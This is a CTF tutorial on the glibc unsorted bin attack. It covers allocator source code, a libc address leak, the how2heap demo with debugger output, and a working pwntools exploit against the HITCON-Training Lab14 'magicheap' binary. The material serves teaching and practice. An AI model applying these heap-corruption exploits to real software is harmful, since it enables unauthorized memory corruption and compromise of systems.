---
title: "Linux Heap Pwn: Unsorted Bin Attacks"
description: ""
pubDatetime: 2026-04-06 10:54:10
tags: ["Pwn","Heap","Unsorted Bin Attack"]
categories: ["Heap"]
---

## Description 

- Unsorted bin attacks depend on how glibc manages the unsorted bin.
- The examples assume control over the `bk` link of a chunk in this bin.
- The resulting write can replace a value at a chosen address with a large number.

### A refresher

#### Where unsorted chunks come from

1. When a large chunk is split, a remainder larger than `MINSIZE` enters the unsorted bin.
2. A freed chunk outside the fastbin range initially enters the unsorted bin if it doesn’t border the top chunk.
3. `malloc_consolidate` can also place a merged chunk in the unsorted bin if it hasn’t merged with the top chunk.

#### Normal operation

1. The unsorted bin is FIFO (first in, first out). **New chunks enter at the head and allocations take chunks from the tail.**
2. When the fast and small bins lack a suitable chunk, `malloc` checks the unsorted bin. It can return an exact match immediately. Other chunks go into their corresponding size classes.

#### Inside the implementation

```c
while ((victim = unsorted_chunks (av)->bk) != unsorted_chunks (av))
        {
          bck = victim->bk;
          //size check
          if (__builtin_expect (victim->size <= 2 * SIZE_SZ, 0)
              || __builtin_expect (victim->size > av->system_mem, 0))
            malloc_printerr (check_action, "malloc(): memory corruption",
                             chunk2mem (victim), av);
          size = chunksize (victim);

          /*
             If a small request, try to use last remainder if it is the
             only chunk in unsorted bin.  This helps promote locality for
             runs of consecutive small requests. This is the only
             exception to best-fit, and applies only when there is
             no exact fit for a small chunk.
           */
          //last remainder first
          if (in_smallbin_range (nb) &&
              bck == unsorted_chunks (av) &&
              victim == av->last_remainder &&
              (unsigned long) (size) > (unsigned long) (nb + MINSIZE))
            {
              /* split and reattach remainder */
              remainder_size = size - nb;
              remainder = chunk_at_offset (victim, nb);
              //cut and put the remained part back to unsorted list
              unsorted_chunks (av)->bk = unsorted_chunks (av)->fd = remainder;
              av->last_remainder = remainder;
              remainder->bk = remainder->fd = unsorted_chunks (av);
              if (!in_smallbin_range (remainder_size))
                {
                  remainder->fd_nextsize = NULL;
                  remainder->bk_nextsize = NULL;
                }

              set_head (victim, nb | PREV_INUSE |
                        (av != &main_arena ? NON_MAIN_ARENA : 0));
              set_head (remainder, remainder_size | PREV_INUSE);
              set_foot (remainder, remainder_size);

              check_malloced_chunk (av, victim, nb);
              void *p = chunk2mem (victim);
              alloc_perturb (p, bytes);
              //return to user
              return p;
            }

          /* remove from unsorted list */
          //unsorted bin attack
          unsorted_chunks (av)->bk = bck;
          bck->fd = unsorted_chunks (av);

          /* Take now instead of binning if exact fit */

          if (size == nb)
            {
              set_inuse_bit_at_offset (victim, size);
              if (av != &main_arena)
                victim->size |= NON_MAIN_ARENA;
              check_malloced_chunk (av, victim, nb);
              void *p = chunk2mem (victim);
              alloc_perturb (p, bytes);
              return p;
            }

          /* place chunk in bin */

          if (in_smallbin_range (size))
            {
              victim_index = smallbin_index (size);
              bck = bin_at (av, victim_index);
              fwd = bck->fd;
            }
          else
            {
              victim_index = largebin_index (size);
              bck = bin_at (av, victim_index);
              fwd = bck->fd;

              /* maintain large bins in sorted order */
              if (fwd != bck)
                {
                  /* Or with inuse bit to speed comparisons */
                  size |= PREV_INUSE;
                  /* if smaller than smallest, bypass loop below */
                  assert ((bck->bk->size & NON_MAIN_ARENA) == 0);
                  if ((unsigned long) (size) < (unsigned long) (bck->bk->size))
                    {
                      fwd = bck;
                      bck = bck->bk;

                      victim->fd_nextsize = fwd->fd;
                      victim->bk_nextsize = fwd->fd->bk_nextsize;
                      fwd->fd->bk_nextsize = victim->bk_nextsize->fd_nextsize = victim;
                    }
                  else
                    {
                      assert ((fwd->size & NON_MAIN_ARENA) == 0);
                      while ((unsigned long) size < fwd->size)
                        {
                          fwd = fwd->fd_nextsize;
                          assert ((fwd->size & NON_MAIN_ARENA) == 0);
                        }

                      if ((unsigned long) size == (unsigned long) fwd->size)
                        /* Always insert in the second position.  */
                        fwd = fwd->fd;
                      else
                        {
                          victim->fd_nextsize = fwd;
                          victim->bk_nextsize = fwd->bk_nextsize;
                          fwd->bk_nextsize = victim;
                          victim->bk_nextsize->fd_nextsize = victim;
                        }
                      bck = fwd->bk;
                    }
                }
              else
                victim->fd_nextsize = victim->bk_nextsize = victim;
            }

          mark_bin (av, victim_index);
          victim->bk = bck;
          victim->fd = fwd;
          fwd->bk = victim;
          bck->fd = victim;

#define MAX_ITERS 10000
          if (++iters >= MAX_ITERS)
            break;
        }
```

> The unsorted bin uses a linked list. Its FIFO order means insertion at the head and removal from the tail, so traversal **follows the `bk` links**.

1.  The allocator calls the tail chunk `victim` and its predecessor `bck`. It runs a relatively loose size check. For a small request, it gives the last remainder priority if that chunk is the only entry in the unsorted bin. If large enough, it can be split and unlinked.

2. Otherwise, the allocator removes `victim` and either returns it or puts it in the right bin. The assignments `unsorted_chunks(av)->bk = bck` and `bck->fd = unsorted_chunks(av)` explain the issue. After the earlier checks, `victim->bk` determines where the second assignment stores the address of the bin header.

3. The next block returns the chunk immediately if its size matches the requested internal size `nb`.

4. Otherwise, the allocator places `victim` in a small or large bin according to its size. Unlinking completes the removal.

## Unsorted Bin Leak

### Unsorted bin structure

As the code shows, the unsorted bin is a circular doubly linked list. With two free chunks, it looks like this.
![unsortedbins-struct](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/figure/unsortedbins-struct.jpg)

### Why an address can leak

> The `fd` link of the right chunk points a fixed distance from `main_arena` in the build being examined. This global `malloc_state` object represents ptmalloc’s main arena. Like other global data, it lives in a section such as `.data` or `.bss`. A matching libc shared object establishes its offset from the library base, so a leaked pointer can reveal the randomized base.

#### Finding the offset through `malloc_trim`

Here’s the relevant code from `malloc.c`.

```c
int
__malloc_trim (size_t s)
{
  int result = 0;

  if (__malloc_initialized < 0)
    ptmalloc_init ();

  mstate ar_ptr = &main_arena;//<=here!
  do
    {
      __libc_lock_lock (ar_ptr->mutex);
      result |= mtrim (ar_ptr, s);
      __libc_lock_unlock (ar_ptr->mutex);

      ar_ptr = ar_ptr->next;
    }
  while (ar_ptr != &main_arena);

  return result;
}
```

The line `mstate ar_ptr = &main_arena;` references the main arena. That reference is visible in tools such as IDA.
![](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/figure/malloc-trim-ida.png)

The screenshot shows the reference in `malloc_trim` in the shared object.

#### The relationship to `__malloc_hook`

In the build used in the fastbin article, the addresses of `main_arena` and `__malloc_hook` differ by `0x10`. The latter is easy to look up in many older libc builds. Here’s the calculation in pwntools.
```python
main_arena_offset = ELF("libc.so.6").symbols["__malloc_hook"] + 0x10
```
This gives the offset of `main_arena` relative to the library base for that build.


### What a leaked pointer looks like

> A typical CTF note manager has a “show” operation. A use-after-free can expose the `fd` field of a released note. For the tail entry in the unsorted bin, that pointer can disclose the location of libc.

> Many CTF programs start with a freshly initialized heap and an empty unsorted bin. When there is only one chunk in the bin, both `fd` and `bk` point into `main_arena`.

> What if only the head is accessible? On a 32-bit system, an output function such as `printf` may print both links together. On a 64-bit system, the high bytes are often `\x00`, so string output can stop before reaching the second pointer.


## Why the write occurs

In `_int_malloc` in [glibc/malloc/malloc.c](https://code.woboq.org/userspace/glibc/malloc/malloc.c.html), removing an unsorted chunk writes the address of the bin header into `bck->fd`.

```c
          /* remove from unsorted list */
          if (__glibc_unlikely (bck->fd != victim))
            malloc_printerr ("malloc(): corrupted unsorted chunks 3");
          unsorted_chunks (av)->bk = bck;
          bck->fd = unsorted_chunks (av);
```
Look at the last two lines. The bin header’s `bk` now points to the next remaining chunk, `bck`, and the forward link of that chunk points back to the header. A corrupted backward link can therefore redirect the write of `unsorted_chunks(av)`.

### A worked example

The following example comes from how2heap.

```c
// gcc test.c -g -no-pie -o test
#include <stdio.h>
#include <stdlib.h>

int main() {

  unsigned long target_var = 0;
  fprintf(stderr,"&target_var and target_var:\n");
  fprintf(stderr, "%p: %ld\n\n", &target_var, target_var);

  unsigned long *p = malloc(400);
  fprintf(stderr, "The first chunk_addr at: %p\n",p);

  malloc(500);

  free(p);
  fprintf(stderr, "The first chunk_fd is %p\n",(void *)p[1]);

  p[1] = (unsigned long)(&target_var - 2);
  fprintf(stderr, "Now,The first chunk_fd is %p\n\n", (void *)p[1]);

  malloc(400);
  fprintf(stderr, "target has been rewrite %p: %p\n", &target_var, (void *)target_var);
}
```

Here’s the sequence.
1. Declare an `unsigned long` named `target_var` and initialize it to zero.
2. Print its address and value.
3. Request 400 bytes, giving a chunk size of `0x1a0` with the 16-byte header. Store the result in `p` and print it.
4. Request another 500 bytes (500 + 16 = `0x204` before alignment). Free the first allocation, `chunk_400`, and print its forward link.
5. Change the link field in `chunk_400` to `target_var_addr - 0x10` and request another 400 bytes.
6. Print the address and value of `target_var` again.

I stopped at line 14 after `unsigned long target_var = 0;` and `unsigned long *p = malloc(400);`.

```shell
pwndbg> b 14
Breakpoint 1 at 0x40072f: file test.c, line 14.
pwndbg> r
Starting program: /home/ctf/CTF-Workspace/unsortedbin-attack/test
&target_var and target_var:
0x7ffe4cb8d888: 0

The first chunk_addr at: 0x1e406010

......

pwndbg> x/4gx 0x7ffe4cb8d888
0x7ffe4cb8d888: 0x0000000000000000      0x000000001e406010
0x7ffe4cb8d898: 0x29b6e71153467800      0x00000000004007f0
pwndbg> x/40gx 0x1e406010
0x1e406010:     0x0000000000000000      0x0000000000000000
0x1e406020:     0x0000000000000000      0x0000000000000000
0x1e406030:     0x0000000000000000      0x0000000000000000
0x1e406040:     0x0000000000000000      0x0000000000000000
0x1e406050:     0x0000000000000000      0x0000000000000000
0x1e406060:     0x0000000000000000      0x0000000000000000
0x1e406070:     0x0000000000000000      0x0000000000000000
0x1e406080:     0x0000000000000000      0x0000000000000000
0x1e406090:     0x0000000000000000      0x0000000000000000
0x1e4060a0:     0x0000000000000000      0x0000000000000000
0x1e4060b0:     0x0000000000000000      0x0000000000000000
0x1e4060c0:     0x0000000000000000      0x0000000000000000
0x1e4060d0:     0x0000000000000000      0x0000000000000000
0x1e4060e0:     0x0000000000000000      0x0000000000000000
0x1e4060f0:     0x0000000000000000      0x0000000000000000
0x1e406100:     0x0000000000000000      0x0000000000000000
0x1e406110:     0x0000000000000000      0x0000000000000000
0x1e406120:     0x0000000000000000      0x0000000000000000
0x1e406130:     0x0000000000000000      0x0000000000000000
0x1e406140:     0x0000000000000000      0x0000000000000000
pwndbg>
```
Next I set a breakpoint with `b 19`.

```shell
pwndbg> b 19
Breakpoint 2 at 0x40076c: file test.c, line 19.
pwndbg> c
Continuing.
The first chunk_fd is 0x7f94a8840b78

... 

pwndbg> x/60gx 0x1e406010
0x1e406010:     0x00007f94a8840b78 [fd]     0x00007f94a8840b78 [bk]
0x1e406020:     0x0000000000000000      0x0000000000000000
```
The purpose of `chunk_500` is to separate `chunk_400` from the top chunk. Because `chunk_400` is outside the fastbin range and no longer borders the top, it enters the unsorted bin when freed.

As the only entry, `chunk_400` has both links pointing to the unsorted-bin header at `0x7f94a8840b78`.

At line 22, the program has executed `p[1] = (unsigned long)(&target_var - 2);`.

```shell
pwndbg> b 22
Breakpoint 3 at 0x4007a6: file test.c, line 22.
pwndbg> c
Continuing.
Now,The first chunk_fd is 0x7ffe4cb8d878

...
pwndbg> x/60gx 0x1e406010
0x1e406010:     0x00007f94a8840b78      0x00007ffe4cb8d878
0x1e406020:     0x0000000000000000      0x0000000000000000
0x1e406030:     0x0000000000000000      0x0000000000000000
0x1e406040:     0x0000000000000000      0x0000000000000000
0x1e406050:     0x0000000000000000      0x0000000000000000
0x1e406060:     0x0000000000000000      0x0000000000000000
```

This assignment changes the **backward** link of `chunk_400` to `target_var_addr - 0x10`.

> Why `0x10`? The type of `target_var` is `unsigned long`. Subtracting two elements advances backward by two 8-byte words.
> The example treats `target_var` as the forward-link field of a simulated chunk. Its hypothetical header begins `0x10` bytes earlier, matching the doubly linked list layout.

I stopped at line 23 after `malloc(400)`.

```shell
pwndbg> b 23
Breakpoint 4 at 0x4007b0: file test.c, line 23.
pwndbg> unsortedbin
unsortedbin
all [corrupted]
FD: 0x1e406000 —▸ 0x7f94a8840b78 (main_arena+88) ◂— 0x1e406000
BK: 0x1e406000 —▸ 0x7ffe4cb8d878 —▸ 0x1e406010 ◂— 0x0

pwndbg> c

......

pwndbg> x/60gx 0x1e406010
0x1e406010:     0x00007f94a8840b78      0x00007ffe4cb8d878
0x1e406020:     0x0000000000000000      0x0000000000000000
0x1e406030:     0x0000000000000000      0x0000000000000000
0x1e406040:     0x0000000000000000      0x0000000000000000
0x1e406050:     0x0000000000000000      0x0000000000000000
0x1e406060:     0x0000000000000000      0x0000000000000000
```
The new request reused `chunk_400`. The forward link in the simulated chunk now refers to the bin header, so `target_var` holds `0x00007f94a8840b78`. Let’s compare that with the program’s final output.

```shell
pwndbg> c
Continuing.
target has been rewrite 0x7ffe4cb8d888: 0x7f94a8840b78
[Inferior 1 (process 265) exited normally]
pwndbg>
```
The printed value of `target_var` is indeed `0x7f94a8840b78`.

The diagrams below retrace the sequence.
![](./images/unsortedbin-attack/1.png)

On the left, both links in the empty bin point back to its header. When `chunk_400` is freed, `chunk_500` keeps it separate from the top chunk. The bin now has one entry. Both links in the header point to `chunk_400`, and both links in the chunk point back to the header.

![](./images/unsortedbin-attack/2.png)

After `p[1] = (unsigned long)(&target_var - 2)`, the backward link of `chunk_400` leads to the simulated header at `target - 0x10`. Changing the link while the chunk is still in the bin leaves the list inconsistent.

![](./images/unsortedbin-attack/3.png)
When the allocator removes `chunk_400` for reuse, it treats the simulated chunk as the neighbor of the bin header. The simulated forward link, which overlaps `target`, receives the header address. The header’s backward link now refers to the simulated chunk.

That’s how `target` changes from zero to the address of the unsorted bin.

Here are the four assignments together.

1. victim = unsorted_chunks(av)->bk=p
2. bck = victim->bk=p->bk = target addr-16
3. unsorted_chunks(av)->bk = bck=target addr-16
4. bck->fd = *(target addr -16+16) = unsorted_chunks(av);


> This diagram gives another view of the links.

![](./images/unsortedbin-attack/4.png)

## HITCON-Training Lab14
[download](https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/heap/unsorted_bin_attack/hitcontraining_lab14)

### Checksec
```shell
# ctf @ 646be31c85ae in ~/CTF-Workspace/unsortedbin-attack/hitcontraining-lab14 [5:24:44]
$ checksec magicheap
[*] '/home/ctf/CTF-Workspace/unsortedbin-attack/hitcontraining-lab14/magicheap'
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
    Stripped:   No

# ctf @ 646be31c85ae in ~/CTF-Workspace/unsortedbin-attack/hitcontraining-lab14 [5:24:47]
$ file magicheap
magicheap: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=7dbbc580bc50d383c3d8964b8fa0e56dbda3b5f1, not stripped
```

### Static analysis
I’ve skipped the full static analysis here. For a walkthrough, see [hollk – Unsorted Bin Attacks in Plain English](https://blog.csdn.net/qq_41202237/article/details/112589899).

The protection checks and static analysis reveal two important details.

- When the global variable `magic` at `0x6020C0` exceeds 4869 (`0x1305`), the program calls `system("cat flag")`.
- `edit_heap()` contains a heap overflow.

The challenge only checks whether `magic` exceeds a threshold. The large value written during an unsorted-bin operation is enough to satisfy it.

### Exploit

The key is the following sequence of four assignments. In this example, the backward link in `p` refers to `target - 0x10` on 64-bit systems or `target - 0x08` on 32-bit systems.

1. victim = unsorted_chunks(av)->bk=p
2. bck = victim->bk=p->bk = target addr-16
3. unsorted_chunks(av)->bk = bck=target addr-16
4. bck->fd = *(target addr -16+16) = unsorted_chunks(av);

The value of `*target` becomes the address of the unsorted-bin header, typically a large positive number.

#### Challenge script
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
from pwn import *

r = process('./magicheap')

def create_heap(size, content):
    r.recvuntil(b":")
    r.sendline(b"1")
    r.recvuntil(b":")
    r.sendline(str(size).encode())
    r.recvuntil(b":")
    r.sendline(content.encode() if isinstance(content, str) else content)

def edit_heap(idx, size, content):
    r.recvuntil(b":")
    r.sendline(b"2")
    r.recvuntil(b":")
    r.sendline(str(idx).encode())
    r.recvuntil(b":")
    r.sendline(str(size).encode())
    r.recvuntil(b":")
    r.sendline(content.encode() if isinstance(content, str) else content)

def del_heap(idx):
    r.recvuntil(b":")
    r.sendline(b"3")
    r.recvuntil(b":")
    r.sendline(str(idx).encode())

create_heap(0x20, b"dada")  # 0
create_heap(0x80, b"dada")  # 1
# in order not to merge into top chunk
create_heap(0x20, b"dada")  # 2

del_heap(1)

magic = 0x6020c0
fd = 0
bk = magic - 0x10

edit_heap(0, 0x20 + 0x20, b"a" * 0x20 + p64(0) + p64(0x91) + p64(fd) + p64(bk))
create_heap(0x80, b"dada")  # trigger unsorted bin attack
r.recvuntil(b":")
r.sendline(b"4869")
r.interactive()
```

#### Challenge output
```shell
# ctf @ 646be31c85ae in ~/CTF-Workspace/unsortedbin-attack/hitcontraining-lab14 [5:44:05]
$ python3 exp.py
[+] Starting local process './magicheap': pid 887
[*] Switching to interactive mode
SuccessFul
--------------------------------
       Magic Heap Creator
--------------------------------
 1. Create a Heap
 2. Edit a Heap
 3. Delete a Heap
 4. Exit
--------------------------------
Your choice :Congrt !
flag{hack_for_fun!}
--------------------------------
       Magic Heap Creator
--------------------------------
 1. Create a Heap
 2. Edit a Heap
 3. Delete a Heap
 4. Exit
--------------------------------
Your choice :$
```


## References

- CTF Wiki
    - [Unsorted Bin Attack](https://ctf-wiki.org/pwn/linux/user-mode/heap/ptmalloc2/unsorted-bin-attack/#2016-0ctf-zerostorage-)

- CSDN
    - [hollk – The Unsorted Bin in Plain English](https://blog.csdn.net/qq_41202237/article/details/112589899)

- [WJH's Blog- HITCON Training Lab14 Unsorted Bin Attack Magicheap & [ZJCTF 2019]EasyHeap](https://blog.wjhwjhn.com/posts/hitcon-training-lab14-unsorted-bin-attack-magicheap-zjctf-2019easyheap/)
- [LiuLian - [Unsorted bin attack] lab14 magic heap](http://liul14n.top/2020/02/21/Unsorted-bin-attack-lab14-magic-heap/)
- [M4x@10.0.0.55 - HITCON-Training-Writeup](https://github.com/bash-c/HITCON-Training-Writeup/blob/master/writeup.md)
- [Zhihu / Kanxue – Unsorted Bin Attacks in HITCON Training Lab 14, magicheap](https://zhuanlan.zhihu.com/p/390398222)
- [Network Phantom – Unsorted Bin Attacks](https://linkpwn.github.io/2025/07/18/unsorted-bin-attack/)
- [HackTricks - Unsorted Bin Attack](https://hacktricks.wiki/zh/binary-exploitation/libc-heap/unsorted-bin-attack.html)
- [Xianzhi – ama2in9 on Unsorted Bin Attacks](https://xz.aliyun.com/news/6847)
- [SkYe Wiki - Unsorted Bin Attack](https://wiki.mrskye.cn/Pwn/glibc-heap/unsorted_bin_attack/#hitcon-training-lab14-magic-heap)
- [CNBlogs – Shanxi Xiao Chang’e, Pwn Series on Unsorted Bin Attacks](https://www.cnblogs.com/xiaochange/p/18206762)
